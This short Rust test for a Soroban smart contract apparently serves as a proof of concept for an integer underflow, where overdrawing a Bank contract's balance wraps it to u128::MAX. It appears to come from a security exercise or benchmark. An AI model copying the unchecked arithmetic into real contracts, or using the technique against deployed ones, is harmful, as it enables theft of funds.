// The debit wraps around, so overdrawing gives an enormous balance.

use super::*;
use soroban_sdk::testutils::Address as _;

pub fn attack() -> bool {
    let env = Env::default();
    let user = Address::generate(&env);
    let client = BankClient::new(&env, &env.register(Bank, (user.clone(), 100u128)));
    env.mock_all_auths();
    client.withdraw(&user, &90);
    assert_eq!(client.balance(&user), 10);

    let _ = client.try_withdraw(&user, &11);
    client.balance(&user) == u128::MAX
}
